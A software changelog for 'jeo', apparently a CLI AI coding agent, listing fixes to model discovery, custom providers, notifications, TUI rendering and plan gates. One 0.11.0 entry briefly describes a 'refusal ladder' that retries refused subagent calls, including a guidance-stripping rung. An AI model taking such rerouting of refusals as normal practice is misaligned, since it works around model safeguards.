- **Live Antigravity model discovery honoured by the picker** (`src/ai/model-discovery.ts`, `src/commands/launch.ts`) — the server's `agentModelSorts` agent IDs are the source of truth: non-chat roles (`tab`/`image`/`audio`/`commit`/`mquery` lists) and `deprecatedModelIds` are excluded, `models/`-prefixed and provider-qualified rows normalize to the same id, and an empty or failed Antigravity list is reported as such instead of being papered over with the static catalog (same rule as OpenAI).
- **Plan identity gate** (`src/commands/approve.ts`, `src/commands/team.ts`) — `approve` requires the persisted consensus hash and re-validates schema, roles, and the current plan digest even on an already-approved plan; `team` refuses a plan without a reviewed hash, persists the hash in team state, and restarts execution when the path, slug, or digest differs from the state it resumes.
- **Completion gate re-checks** (`src/agent/engine.ts`, `src/agent/loop-guards.ts`) — every explicit or prose completion is evaluated against the latest verification evidence; a later failed check invalidates an earlier pass, and after `MAX_DONE_CORRECTIONS` (3) rejected attempts the turn stops with `done:false` and the reason instead of a fourth correction.
- **Autopilot ratchet failure semantics** (`src/autopilot.ts`, `ralplan`/`ultragoal` wrappers) — a failed evaluator can never KEEP; a failed `--on-revert` rollback is logged as `rollback_failed` with the error and halts with exit code 1 instead of recording a reverted step that did not happen; engine `ok:false` propagates as a non-zero exit from the CLI wrappers.
- **Telegram destination hygiene** (`src/commands/notify.ts`, `src/agent/notify/telegram-daemon.ts`) — changing the bot or chat no longer inherits the previous allowlist or per-session topic map; concurrent setup saves cannot interleave stale credentials; stopping the daemon settles every pending steer/cancel ACK; a SIGTERM during startup exits 0 instead of reporting a failed start.

### Changed
- **Notification configuration unified** — one daemon manages Telegram, Discord, and Slack. `notify` operations accept `--provider telegram|discord|slack` (default: `telegram`); `jeo daemon start|stop|status|reload` operates on the shared daemon without a provider selector.
- **Setup output accuracy** — setup confirms bot identity and channel/chat access, but does NOT claim "live bot verification"; health/test commands are explicit.

### Fixed
- **Delayed Node inspector startup detection** (`src/agent/debug-session.ts`) — `waitForInspectorUrl` now retains one pending stream read across 200ms timer ticks and clears it only after consuming a read result. A late inspector URL is no longer lost to an abandoned read. Verified with an actual Node inspector whose first stderr chunk is delayed 250ms.
- **Upstream PID-reuse tests stamped `Date.now()` on a minutes-old test process** (`test/notify-daemon-control.test.ts`) — the guard correctly read that as a start-time mismatch once the suite had run for more than 10 s, so two tests failed only in a full run. The fixtures now record the process's real start time; the guard is unchanged.

### Verified
- `bun run typecheck` clean; isolated `bun test` (temp `HOME`/`JEO_CONFIG_DIR`, hooks off, 30 s timeout) — **3634 pass, 0 fail** across 329 files, 13,789 assertions.
- Telegram exercised live: real send, two successful `getUpdates` polls over a 70 s foreground monitor, clean SIGTERM shutdown, lock released. Antigravity live discovery returned the account's current eight ids and a smoke request on `gemini-3.6-flash-low` answered `OK`.

## [0.11.2] - 2026-09-30
_OpenAI model pickers now follow the authenticated API and Codex catalogs, including subscription-only models, without hidden or stale entries._

### Fixed
- Use Codex `visibility` for ChatGPT model discovery; retain visible subscription-only models even when `supported_in_api` is false. Keep modern GPT Codex models in API-key discovery and fetch both catalogs when both credentials are configured.
- Preserve the full OpenAI model list by default, de-duplicate picker rows, and keep empty or failed live results honest instead of fabricating availability from a static snapshot.
- Replace account-scoped OpenAI model observations on refresh, migrate old caches, and separate authentication sources and custom endpoints. Use stored account identity for opaque OAuth credentials and the proxy's own API key for custom endpoints.

### Validation
- Regression coverage for visibility, dual credentials, complete lists, account headers, proxy scoping, cache replacement, and authoritative empty catalogs.

## [0.11.1] - 2026-08-25
_Every non-interactive `jeo` run hung forever once Telegram notifications were configured — `echo "..." | jeo`, `jeo -p "..."` in CI, any scripted use. The work completed and the command returned; the process just never exited._

### Fixed
- **A one-shot run never exited when `notifications.enabled` was set** (`src/agent/notify/session-endpoint.ts`, `src/commands/launch.ts`) — `startSessionNotifyEndpoint` binds a `Bun.serve` socket plus a snapshot-poll `setInterval` for the whole launch lifetime, but its teardown lived only on the interactive REPL's exit path. A one-shot run leaves through one of ~17 early `return`s, none of which reach it, so the listening socket and the ref'd timer kept the event loop alive indefinitely. Fixed on both sides: the server and poll timer are now `unref`'d so the endpoint can never be the reason the process stays up, and the entire one-shot block is wrapped in a `try/finally` that stops the endpoint — which also removes the session discovery file, so the Telegram daemon stops dialling a dead socket after a scripted run.
  - This was invisible for two compounding reasons: it only reproduces on a machine with notifications actually configured, and Bun timers/servers do not appear in `process._getActiveHandles()` — so the hung process reported **zero** active handles while refusing to exit. It was found by monkey-patching `setInterval`/`setTimeout` to record creation sites and dumping the still-ref'd ones after `dispatch()` returned.
- **The `bashTool` orphan-reaping assertions compared raw command output to the string `"0"`** (`test/tools-fs.test.ts`) — `bashTool` merges stdout and stderr, so any warning `pgrep` wrote to stderr false-failed a run in which zero strays actually existed. The count is now parsed rather than string-matched, and the orphan check is gated on process enumeration actually working (hardened sandboxes answer `pgrep: Cannot get process list`). The abort **contract** itself (`success:false` / `"Command aborted"`) is still asserted unconditionally, so a restricted host keeps covering the behaviour that matters.

### Added
- `test/notify-endpoint-exit.test.ts` — pins the exit contract deterministically by pointing `JEO_CONFIG_DIR` at a temp config with notifications ON, rather than depending on the developer's real `~/.jeo/config.json`. Covers both halves independently: the `finally` teardown (one-shot exits, no leftover discovery file) and the `unref` guard (any future path that forgets `stop()` still cannot pin the process open).

### Verified
- `bun run typecheck` clean; `bun test` **3348 pass, 0 fail** — down from 22 failures two releases ago and 6 at 0.11.0. Suite wall time also dropped ~148s → ~88s, since the hung specs no longer burn their full 25s/5s timeouts.
- The unref guard was verified by reverting it and confirming the new unit test fails, then restoring it.

## [0.11.0] - 2026-08-25
_One bad boundary check was corrupting agent context, subagent fan-out, and the Telegram daemon's kill safety at the same time — and none of the three looked related from the outside._

### Fixed
- **The project-context parent walk did not stop at the home directory when `$HOME` was unset** (`src/agent/context-files.ts`) — the boundary was `process.env.HOME ? path.resolve(...) : null`, and a `null` guard never fires. `$HOME` is genuinely absent in bare Docker images, systemd units without `User=`, `env -i` wrappers and several CI runners, so on those hosts the walk climbed *past* the user's home into `/Users`, `/home` or `/` and spliced whatever `AGENTS.md` / `CLAUDE.md` lived there straight into the system prompt — on a shared machine, potentially another account's. Now resolved through `os.homedir()` (the OS user database, which answers correctly without the env var), the boundary test is "at or **above** home" so it also holds when the working directory is outside the home subtree entirely, and a `MAX_PARENT_WALK_DEPTH` cap makes walking the whole filesystem structurally impossible.
- **The user-global guidance scan read the current working directory when `$HOME` was unset** (`src/agent/context-files.ts`) — roots were built with `path.join(process.env.HOME || "", ".agents", "rules")`, and `path.join("", …)` yields a **relative** path, so the "user global" scan silently read `./.agents/rules` and presented a project's own files as the user's global config. No resolvable home now means no home roots, full stop.
- **Subagent fan-out burned an extra dispatch per refusal** (`src/agent/task-tool.ts` path, via the same context bug) — the leaked ancestor context made the refusal ladder's rung 3 (guidance-strip) fire as a real retry instead of the intended no-op, so every uncategorized refusal cost 4 model calls where 3 were budgeted, against `MAX_SUBAGENT_REROUTES`.
- **The Telegram daemon's PID-reuse guard silently degraded to a bare `kill(pid, 0)`** (`src/agent/notify/daemon-control.ts`) — `processStartTimeMs` had a single point of failure in `ps`, which is exactly what is missing where daemons actually run: distroless/scratch containers ship no `ps`, and hardened sandboxes block the setuid `/bin/ps`. With the start-time check unavailable, `jeo daemon stop` would happily `SIGTERM` a recycled PID belonging to an unrelated process. Added a `/proc/<pid>/stat` + `/proc/uptime` fast path (Linux, no subprocess, works in distroless) ahead of `ps`, and split the result into `{ alive, verified }` via the new `inspectLockOwner` so the two facts stop being conflated.

### Added
- **`config.subagentConcurrency`** (`resolveFanoutLimit`, default 4, clamped 1..16) — fan-out concurrency is now tunable per machine instead of a hardcoded `MAX_FANOUT`. Four concurrent Anthropic streams trip a Tier-1 rate limit immediately, turning a fan-out into a backoff storm that is *slower* than running sequentially; accounts with headroom can raise it. Bounds both the `task` tool's `tasks[]` batch and the `eval` tool's `parallel`/`pipeline` helpers.
- **Retired-model registry** (`src/ai/model-retirements.ts`) + a `jeo doctor` check that names the exact stale config key. Alias expansion already reroutes a sunset id to its successor, which means a stale pin keeps working and the user is *never told* their `defaultModel` / `roles.*` / `subagents.<role>.model` is out of date — until the alias is eventually dropped and every turn starts 404-ing. `findRetiredPins` reports the location, the replacement and why, and the table is constrained to same-provider successors so nobody is silently moved to another vendor.
- **`daemonStatus().ownerVerified`**, surfaced by `jeo daemon status` — says outright when the host cannot report process start times, so "running" is not mistaken for "verified".

### Changed
- README (en/ko/ja/zh): custom-provider registry in the highlights, the `/provider add|list|remove|presets` row in the slash table, and new Configuration sections for `customProviders` and `subagentConcurrency`.

### Verified
- `bun run typecheck` clean; `bun test` **3339 pass**, failures down from **22 to 6** against the 0.10.0 baseline. The 16 fixed are real (13 context/fan-out, 3 daemon); the remaining 6 are sandbox-only (`bashTool` child signals, REPL stdin-EOF and `--resume` spawn timeouts) and unrelated to this change.
- 3 PID-reuse tests are now capability-gated (`canVerifyProcessStartTime`) rather than failing on hosts without `ps`//proc, with 2 new tests pinning the **degraded** contract so the fallback path stays covered everywhere.
- 8 new tests in `test/model-retirements-fanout.test.ts`; `test/context-files.test.ts` isolation corrected to an empty temp `HOME` (deleting `$HOME` no longer isolates, by design).

## [0.10.0] - 2026-08-25
_jeo could only be pointed at ONE user-supplied endpoint (`config.openaiBaseUrl`), and doing so rebound the built-in `openai` provider: it stole the `openai/` routing prefix, collided with real OpenAI model ids, and could not speak the Anthropic Messages protocol at all. There was no way to run a company LiteLLM proxy and a self-hosted vLLM box at the same time, or to reach either from a script._

### Added
- **Named custom providers (`config.customProviders`)** (`src/ai/providers/custom-providers.ts`) — register any OpenAI- or Anthropic-compatible endpoint as a first-class provider with its own routing prefix, base URL, wire protocol, credential source (env var or literal key), model list and default model. Registered providers are published through the SAME `openaiCompatDef` lookup the compiled-in catalog uses, so routing, live `/models` discovery, `/model`, provider status, pickers and credential resolution pick them up with no new per-call-site branching. Validation is strict and actionable at registration time: provider ids must match `^[a-z0-9][a-z0-9._-]*$` (a `/` would collide with the `<provider>/<model>` separator), built-in ids are reserved, and base URLs must be absolute `http(s)` — so a typo fails with one clear message instead of an opaque fetch error at the first inference call. A single malformed row is skipped with its reason rather than failing the whole config.
- **15 provider presets** (`src/ai/providers/provider-presets.ts`) — one-flag onboarding for known gateways: `litellm`, `vllm`, `sglang`, `llama-cpp`, `azure-openai`, `vercel-ai-gateway`, `cloudflare-ai-gateway`, `openai-compatible-proxy`, `anthropic-compatible-proxy`, `glm`, `alibaba-token-plan`, `cline-pass`, `commandcode-goat`, `ollama-cloud`, `github-copilot`. Parameterized presets (proxies the user runs) require `--base-url`; fixed presets pin theirs and reject one.
- **`jeo provider` CLI** (`src/commands/provider.ts`) — `list` / `add` / `remove` / `presets` / `test`, sharing the exact planners the slash command uses so the two surfaces cannot drift. `jeo provider test <id>` probes the endpoint and reports credential source and endpoint health separately ("no key" and "wrong URL" need different fixes), exiting non-zero on failure so CI and provisioning scripts can gate on it. `add` runs the same probe automatically without refusing the write — registering an endpoint before its key exists is legitimate.
- **`/provider list`, `/provider remove <id>`, `/provider presets`**, plus `/provider add --id/--preset/--compat/--api-key-env/--api-key/--model/--label/--force`, with autocomplete for preset ids and — on `remove` — only custom ids, since the command refuses built-ins.

### Changed
- **Provider ordering is now one shared ranking** (`src/ai/provider-ranking.ts`) used by the model picker: usable → broken-credential → curated famous list → the rest. The picker previously sorted by `PROVIDER_NAMES.indexOf`, which returns `-1` for a provider that is not compiled in — so a user's own custom provider sorted ABOVE the provider they were actually logged into. A stored-but-unusable login now also ranks above untouched providers, because it is the one that needs attention.
- `ProviderName` accepts custom ids alongside the literal union, and `describeAllProviders()` / `allProviderNames()` include custom providers so they are never invisible in the UI meant to expose them.
- `/provider add --base-url <url>` with no `--id` is unchanged (still rebinds the built-in `openai` endpoint), and now points at the named alternative. `/provider add clear` explicitly leaves custom providers alone.

### Fixed
- **`resolveProvider()` ignored custom routing prefixes** (`src/ai/model-manager.ts`) — it matched against the static `OPENAI_COMPAT_NAMES` snapshot, so `my-proxy/some-model` fell through every prefix check and hit the final `anthropic` fallthrough, silently routing a custom-provider request to Anthropic. Now matches against the live built-in + custom name list.
- **Removing a custom provider whose id shadowed a built-in unregistered the BUILT-IN adapter** (`src/ai/register-providers.ts`) — a hand-edited row named e.g. `groq` would overwrite the shipped adapter on load and delete it on removal, leaving a compiled-in provider unreachable for the rest of the session. Shadowing rows are now inert at the adapter layer too, matching the lookup layer which already prefers built-ins.
- `normalizeCustomBaseUrl("localhost:1234/v1")` reported "must use http or https (got 'localhost')" because `new URL()` happily parses that as a `localhost:` scheme; a missing authority marker is now detected first and reported as the missing-scheme error it actually is.

### Verified
- `bun run typecheck` clean; `bun test` shows no new failures against the 0.9.17 baseline.
- 88 new tests across `test/custom-provider-registry.test.ts`, `test/provider-presets-ranking.test.ts`, `test/provider-slash-add.test.ts` and `test/autocomplete.test.ts`.
- End-to-end against a live local OpenAI-compatible gateway: `jeo provider add --preset openai-compatible-proxy --id gw --base-url http://localhost:4599/v1` registered it and reported the missing credential (exit 1); with the key exported, `jeo provider test gw` discovered both served model ids and exited 0.

## [0.9.17] - 2026-08-18
_Live model discovery already existed (`listProviderModels`/`discoverModels`), but only `jeo auth login openai` ever called it — logging into Anthropic or Antigravity left the account pinned to the maintained static catalog snapshot until the next unrelated live-discovery call happened to run._

### Added
- **`jeo auth login anthropic` / `jeo auth login antigravity` now fetch and cache the account's live model list immediately after login**, matching the existing OpenAI/Codex behavior (`src/commands/auth.ts`) — the prior `reportOpenAiCodexModels` helper was generalized into `reportLiveModels(provider)` (driven by a `LIVE_MODEL_REPORT_PROVIDERS` set covering `openai`/`anthropic`/`antigravity`) so a freshly logged-in Anthropic or Antigravity account immediately shows its real, current model ids (e.g. newly released Claude/Gemini models not yet in the bundled static catalog) instead of waiting for the next launch's background discovery. The result is persisted via the existing `writeModelCache` so the very next `jeo` launch rehydrates it before any network call. Verified live: `listProviderModels("anthropic", …)` and `listProviderModels("antigravity", …)` both returned real, larger-than-catalog model sets (10 and 11 ids respectively) against live logged-in accounts, and the merged cache file reflected all three providers correctly.


## [0.9.16] - 2026-08-18
_Routing looked broken while it was actually working: the idle status bar and `/compact`/`/handoff` never reflected which model `routePrompt` actually routed to._

### Fixed
- **`/route on`'s footer/status bar and `/compact`/`/handoff` model budget kept showing the pre-routing default model instead of what was actually routed** (`src/commands/launch.ts`) — the idle status bar (`statusBarLine`) and `/compact`'s/`/handoff`'s `activeModel` all recomputed `sessionModel || defaultModel` from scratch every render, which has no idea what `routePrompt` actually picked for the last turn. With routing on, a turn would genuinely route to (and reply from) e.g. `claude-sonnet-5`, but the footer kept showing `claude-opus-5` (the unrouted default) the whole time — indistinguishable from routing silently doing nothing. Fixed by tracking `lastActiveModel` (the model that actually served the most recently completed turn) and reading it first everywhere the idle/compaction UI previously assumed `sessionModel || defaultModel` was the truth.


## [0.9.15] - 2026-08-18
_The 0.9.14 fix wired `promptInput` into the `$a $b …` one-shot skill-chain's `io.input`, but that chain runs before the interactive REPL's own `readline.Interface` exists — so a bundled workflow skill (`$deep-interview`, with or without `--tmux`) invoked directly from the command line still froze forever on its first question._

### Fixed
- **One-shot `$skill` workflow invocations (`jeo launch "$deep-interview …"`, incl. under `--tmux`) still hung on the first question** (`src/commands/launch.ts`) — `runOneSkillShot`'s pre-REPL dispatch (used for `jeo launch "$a $b … [intent]"` at startup, BEFORE the interactive REPL's `promptInput`/`readline.Interface` are constructed) referenced `promptInput` inside its `io.input` closure. The instant the workflow engine asked its first question, that reference threw a TDZ `ReferenceError: Cannot access 'promptInput' before initialization` — caught internally and stashed into session history (never printed to the terminal), so the visible symptom was a frozen prompt with no error, indistinguishable from the 0.9.14 hang. Fixed by omitting `input` from this pre-REPL `io` block entirely: no other `readline.Interface` exists yet at this point, so `deep-interview.ts`'s own fallback `createInterface({input: process.stdin, ...})` (used whenever `opts.io?.input` is absent) has nothing to fight over raw mode with — the same fallback the interactive `runSkillInvocation` sibling path never needed to touch, since it always ran after `promptInput` was already declared.


## [0.9.14] - 2026-08-04
_A `$a $b … [intent]` skill-chain invocation of a bundled workflow skill (deep-interview/ralplan/team/ultragoal) hung forever with no error and no prompt._

### Fixed
- **`$a $b …` skill-chain workflow invocations hung silently** (`src/commands/launch.ts`) — the chain path (`runOneSkillShot`) wired `io.output` to a bundled workflow engine but omitted `io.input`. `runDeepInterviewEngine` (and the other workflow engines) only spin up their own `readline.Interface` on `process.stdin` when `opts.io?.input` is absent; the interactive REPL already owns a `readline.Interface` on the same stdin via `promptInput`, so the two interfaces silently fought over raw mode — no prompt was ever drawn and no input was ever delivered, so the workflow just hung forever. The sibling single-invocation path (`runSkillInvocation`) already wired `promptInput` through `io.input`; the chain path now does the same (including the preview-arm/disarm dance around the prompt).

### Verified
- `bun run typecheck` clean.
- `test/deep-interview-noninteractive.test.ts`, `test/launch-flags.test.ts` pass.
- `test/launch-repl-eof.test.ts`'s 2 failures are pre-existing (reproduce identically on the unmodified branch).


## [0.9.13] - 2026-08-03
_The provider-login browser tab now actually goes away — by itself on macOS, by a working button everywhere else._

### Fixed
- **The OAuth login tab stayed open after "Login complete"** (`src/auth/callback-server.ts`, new `src/auth/browser-tab.ts`) — two separate defects:
  - The page decided whether the close worked from `window.close()`'s return value, which is `undefined` on EVERY browser. The failure branch therefore always ran and hid the "Close" button on the first countdown tick, so the tab was left open with its only manual control gone. Success is now inferred from the document actually going away (`pagehide` / `document.hidden`); the button stays visible and re-attempts on every press, and the countdown hint is replaced by an explicit "press ⌘W / Ctrl+W" instruction only when the browser refuses.
  - `window.close()` cannot close a tab the page's own script did not open, and jeo hands the auth URL to the OS (`open` / `xdg-open` / `start`), so the request was always ignored. jeo now closes the tab from the OUTSIDE on macOS: after the callback page is served, it lists running processes (no Automation permission needed), builds an AppleScript naming ONLY the browsers that are actually running, and closes just the tabs whose URL contains this login's `localhost:<port>/callback`. `window.open("","_self")` is also tried first for the engines that still honor the legacy self-adopt, and the countdown is 3s instead of 5s.
- **A single missing browser silently disabled the whole close script** — AppleScript resolves app terminology at COMPILE time, which `try` cannot guard, so one static `tell application "Arc"` block on a machine without Arc made the entire script fail to compile and close nothing (`osacompile`: "Expected class name but found property"). The script is now generated only for browsers found in the live process list.

### Added
- `JEO_AUTH_TAB_CLOSE=0` opts out of the OS-level tab close entirely; the attempt is hard-capped at 2s, never surfaces an error, and is skipped when the login finished through a manual code paste (no tab of ours was ever rendered).

### Verified
- Real Chromium (Playwright) against the actual served page: the scripted close is refused exactly as it is for a real OAuth tab, and the page survives intact — URL unchanged (`window.open("","_self")` does not blank it), "Login complete ✓" still rendered, countdown hint swapped for the manual instruction, Close button still visible; `window.close()` is invoked once by the countdown and again on every button press (the old build stopped after the first).
- `osacompile` on the generated AppleScript: fails on the full browser list (reproducing the compile bug) and compiles cleanly for the running-process-derived list.
- `closeAuthTab` against a live loopback callback URL returns in ~2s without hanging when macOS withholds Automation permission, so a login can never stall behind it.
- Suites: oauth, browser-tab, openai-oauth, antigravity-login, kimi-oauth, oauth-lock, auth-matrix, doctor — 53 pass / 0 fail. `bun run typecheck` clean, `bun run pack:check` 283 files.

## [0.9.12] - 2026-08-02
_Fixes the boxed prompt's stolen keystrokes, drifting caret, and paste/attachment spacing under `jeo --tmux`._

### Fixed
- **A lone `Esc` swallowed the next keystroke — including the first character of a command or a paste** (`src/commands/launch/input.ts`) — a standalone `Esc` byte is a valid bracketed-paste-marker prefix, so the prompt filter carried it and re-prepended it to the NEXT stdin chunk. Forwarded that way, readline's key decoder read `ESC` + `z` as meta-z and consumed the character: after clearing the box with Esc, typing `zebra` produced `ebra`, and typing `/route off` produced `route off` — no longer a slash command, so it was sent to the model as a prompt and routing stayed on (the "`jeo --tmux` 에서 `/route off` 가 안 먹힌다" report). A carried `Esc` that cannot begin an escape sequence is now dropped before readline sees it (jeo already owns Esc on its own raw-stdin keypress listener); an `ESC x` pair delivered in ONE chunk is still a real Alt/Meta chord and passes through untouched.
- **The painted caret drifted right of the real insertion point in any draft containing emoji** (`src/tui/components/input-box.ts`) — the box mapped `rl.cursor` (UTF-16 code units) onto a CODE-POINT index, so every surrogate pair before the caret shifted it one column and `←` after an emoji appeared not to move at all. `wrapWithCursor`/`caretCells` now index by code unit (a surrogate pair keeps both offsets addressable), and every offset returned to readline by the Up/Down and row-Home/End helpers snaps to a whole character.
- **A drag-and-dropped image left the next typed word glued to its tag** (`src/util/file-attachment.ts`) — `attachImagePaths` trimmed the tag's trailing space, so `[image #1]` + typing became `[image #1]please`, while the Ctrl+V path (`insertImageTag`) kept one space. Both attach paths now leave exactly one trailing space at end-of-draft with the caret parked after it. Dropped/typed `~/…` paths are also expanded to the home directory (gjc parity), so `~/Downloads/shot.png` attaches instead of being sent to the model as literal text.
- **A paste made WHILE a turn was running lost its line structure** (`src/commands/launch/input.ts`, `src/commands/launch.ts`) — the live-turn capture trimmed every pasted line and space-joined them, so a pasted code block/stack trace arrived at the next prompt as one flattened line with its indentation gone, and a large paste split across stdin reads gained a stray space wherever the read boundary fell (`hello wo` + `rld` → `hello wo rld`). Mid-turn pastes now fold line breaks to the same `MULTILINE_SENTINEL` the idle path uses and append verbatim; the live box and the mid-turn steering/command paths expand that sentinel, so the model never sees the private-use character. `JEO_NO_MULTILINE=1` degrades to the old space join, which is the only mode where the sentinel is not expanded on submit.

### Verified
- Live in tmux (`jeo --tmux` inner process, real PTY, caret cell read back with `tmux display-message -p '#{cursor_x},#{cursor_y}'`): Esc → `zebra` stays `zebra`; Esc → `/route off` prints `routing: off (this session)`; `←` after `안녕하세요 테스트😀😀` steps 24 → 22 → 20 columns; a dropped `assets/icon.png` renders `look at [image #1] please` with the caret exactly at column 28; `~/…` and backslash-escaped paths attach.
- Suites: input-box, vertical-cursor, box-vertical-nav, prompt-key-filter, row-home-end-filter, extended-key-decode, mouse/terminal-report filters, file-attachment, image-attachments, input-history, new-input-first, launch-flags, slash, tmux — 215 pass / 0 fail. `bun run typecheck` clean. (`test/team-subagent.test.ts` timeouts are pre-existing and reproduce with these changes stashed.)
- Mid-turn paste: a bracketed paste delivered WHILE a turn runs kept its line breaks and indentation in the live box (`def run():` / `    return 1`), and a paste split across stdin reads no longer gains a stray space at the boundary.

## [0.9.11] - 2026-07-30
_Imports GJC v5 sessions safely, exposes bounded slash controls, and gates the release artifact before publication._

### Added
- **Read-only GJC v5 session continuation** (`/resume gajae:<session-id>[#<leaf-entry-id>]`) — imports only exact version 5 JSONL sessions into a fresh Jeo v1 session, preserves SHA-256 and source session/leaf provenance, supports deterministic branch/tool/image/patch errors, and never writes the GJC format.
- **Slash command parity** — `/changelog [--full]` uses the existing release-notes renderer, `/jobs` controls the existing session `JobRegistry`, and `/resume gajae:` provides a TTY picker with a non-TTY list-only fallback.
- **Account-scoped OpenAI Codex discovery** — live/cache model rows are scoped to the authenticated OAuth account; `gpt-5.3-codex-spark` is accepted only from that account's Codex Responses model list with `supported_in_api !== false`.

### Changed
- **Release verification** — Chromium rendering/screenshot checks, exact-SHA check-only CI, and packed-artifact smoke gates are now required before a 0.9.11 release.
- **Upstream parity baseline** — the gajae-code review is pinned to commit `5224493208ab11549fa3d48cc699f21114eed518`; only evidence-backed deltas are carried into Jeo.
- **Provider catalog safety** — no unverified static provider rows were added; API-key discovery cannot widen the OAuth Codex allow-list.

### Verified
- Verification results are recorded only after the complete release gate has run.

## [0.9.10] - 2026-07-27
_`jeo update` now verifies the binary you actually run, and recovers from bun's stale registry cache._

### Fixed
- **`jeo update` claimed success while the machine still ran the old build** (`src/commands/update.ts`) — a package manager's zero exit was treated as proof of an update. In practice bun can fail to resolve a just-published version (`No version matching "x.y.z" ... (but package exists)`) from a stale manifest, jeo then fell back to npm, npm installed into a prefix the user's PATH does not resolve, and the command printed `Successfully installed` while `jeo --version` still reported the previous release. The install now retries bun with `--force` (which re-resolves against the registry) before falling back to npm, stops only once the binary on PATH reports the requested version, and reports a stale active binary as a failure (exit 1, `installed: false` in `--json`) with the exact recovery commands.

### Verified
- Update suite: 33 pass / 0 fail, including the new stale-active-binary failure, its `--json` shape, and the bun `--force` retry ordering.
- Reproduced live: `bun install -g jeo-code@0.9.9` resolved nothing from cache while `--force` installed it correctly.

## [0.9.9] - 2026-07-27
_Root-causes the frozen `jeo --tmux` TUI: the window was pinned to its launch size, so resizing the terminal only cut the view._

### Fixed
- **`jeo --tmux` no longer freezes the window at its launch geometry** (`src/commands/launch.ts`, `src/commands/launch/tmux.ts`) — the pre-attach `tmux resize-window` flipped the window's `window-size` option to `manual` as a documented side effect, permanently detaching it from the attached client. Resizing the terminal then left the tmux window frozen: the pane was shown cut/letterboxed and jeo never received SIGWINCH, so no amount of in-app reflow could help. The redundant `resize-window` is gone (`new-session -x/-y` already sizes the detached window), and every jeo-owned session now explicitly asserts `window-size latest`, which also protects users whose `tmux.conf` sets `manual` globally.

### Verified
- Live tmux 3.6a: attached client 100x30 → window 100x29, 140x40 → 140x39, 72x20 → 72x19, with the TUI reflowing at each step.
- Control run reproducing the old behaviour: with `window-size manual` the window stayed 80x24 under a 120x36 client (the reported truncation); restoring `latest` recovered instantly.
- tmux suite: 18 pass / 0 fail, including new assertions that the launch flow never issues `resize-window` and always sets `window-size latest`.

## [0.9.8] - 2026-07-27
_The provider model list now persists and rehydrates, so an account's live models survive across launches (gjc parity)._

### Added
- **Persistent live model catalog** (`src/ai/model-cache.ts`) — every successful discovery is written to `~/.jeo/model-catalog-cache.json` and rehydrated at the next launch, before any network call. `jeo auth login openai` persists the account's Codex list immediately.

### Fixed
- **Newly released OpenAI models were rejected at cold start** (`src/ai/model-cache.ts`, `src/commands/launch.ts`) — the OAuth Codex gate only knew the maintained static snapshot until this launch's own discovery landed, so an account that already serves `gpt-5.6-luna`/`-sol`/`-terra` could not select them for the first seconds of a session. Rehydration seeds the gate, routing, and the pickers from the account's own last-reported list.
- **Cold-start model completion fell back to the static catalog** (`src/commands/launch.ts`) — tab completion and `modelsForProvider` now use the persisted per-provider lists until live discovery replaces them.

### Verified
- Model cache suite: 11 pass / 0 fail (round-trip, gate rehydration, api_key vs oauth scoping, offline/merge safety, corrupt-file degradation, test-write hermeticity).
- Model/provider suite: 169 pass / 0 fail across discovery, catalog, routing, pickers, `/model`, OpenAI OAuth, and autocomplete.
- Live account check: discovery persisted 4 providers; a fresh process turned `gpt-5.6-luna` from rejected into servable purely from disk.

## [0.9.7] - 2026-07-27
_Fixes the broken 0.9.3-0.9.6 npm releases: `jeo` and `jeo --tmux` crashed at startup right after `jeo update`._

### Fixed
- **Published package no longer crashes on launch** (`src/agent/monitor-tool.ts`, `src/agent/monitor-registry.ts`) — the `monitor` tool modules that `src/commands/launch.ts` and `src/commands/launch/slash-handlers.ts` import were never committed, so releases 0.9.3-0.9.6 shipped without them and every `jeo` / `jeo --tmux` run died with `Cannot find module '../agent/monitor-tool'`. Both modules (and their tests) are now part of the repository.

### Changed
- **Release gate verifies the artifact, not just its file list** (`scripts/check-package.ts`, `.github/workflows/npm-publish.yml`) — `bun run pack:check` now resolves every relative import inside the packed files against the packed set, asserts the required entrypoints, rejects untracked or test/CI paths, and CI additionally unpacks the real tarball and imports the launch module graph before publishing.

### Verified
- Ran the new gate against the v0.9.6 tag: it reports the three missing-module imports that broke that release.
- Packed-tarball boot smoke: `src/cli/runner.ts` + `src/commands/launch.ts` import cleanly from the unpacked artifact.
- Live `jeo --tmux` from the published install renders the TUI instead of exiting with a module error.

## [0.9.6] - 2026-07-27
_Resize-safe ledger flush and terminal clear handling after viewport shrink._

### Fixed
- **TUI ledger/clear cursor anchoring** (`src/tui/renderer.ts`) — clamps `insertAbove()` and reserve-mode `clear()` to the current visible row count, preventing asynchronous ledger flushes or finish-time cleanup from overshooting a newly shrunken terminal bottom margin.

### Verified
- Renderer resize suite: 25 pass / 0 fail, including shrink-before-ledger and shrink-before-clear paths.
- LaunchTui integration: real ledger flush remains cursor-bounded when a 40-row viewport shrinks to 6 rows before repaint.
- `bun run typecheck`: clean.

## [0.9.5] - 2026-07-27
_Resize-safe live TUI rendering for terminal viewport shrink/grow transitions._

### Fixed
- **TUI viewport shrink anchoring** (`src/tui/renderer.ts`) — bounds differential row walks and cursor movement to the visible terminal height, preventing clipped frames from moving the repaint anchor past the bottom margin and corrupting subsequent footer/input rendering.

### Verified
- Renderer resize suite: 24 pass / 0 fail, including a viewport shrink below the previous frame and recovery after growth.
- LaunchTui resize integration: real renderer output remains scroll-free and cursor-bounded during a live 30-row → 6-row transition.
- `bun run typecheck`: clean.

## [0.9.4] - 2026-07-27
_Real OpenAI/Codex model discovery after login, npm package-content hardening, and pinned self-update support._

### Added
- **Live OpenAI/Codex models after login** (`src/commands/auth.ts`, `src/ai/model-discovery.ts`) — immediately probes the authenticated account's Codex models endpoint after manual or interactive OpenAI login, prefers that OAuth credential for the report, and keeps login successful when discovery is unavailable.
- **Pinned self-update targets** (`src/commands/update.ts`) — `jeo update --version <semver>` resolves and installs an exact published release without falling back to npm `latest`.

### Fixed
- **npm package-content CI guard** (`.github/workflows/npm-publish.yml`) — asserts `npm pack --dry-run --json` against git-tracked files, required release files, and forbidden test/runtime artifacts before publishing.

### Verified
- Release-focused suite: 148 pass / 0 fail across model discovery, update, package workflow, Codex responses, model manager, and catalog tests.
- `bun run typecheck`: clean.
- Clean-worktree package manifest excludes the previously leaked monitor/playwriter files.

## [0.9.3] - 2026-07-26
_Released Telegram integration reliability improvements adapted from GJC v0.11.10, with safe jeo-native behavior and live verification._

### Fixed
- **Telegram Bot API flood-control cooldown** (`src/agent/notify/telegram-api.ts`) — honors HTTP 429 `retry_after` responses with a bot-wide, bounded cooldown; non-polling calls suppress safely while `getUpdates` remains available for recovery.
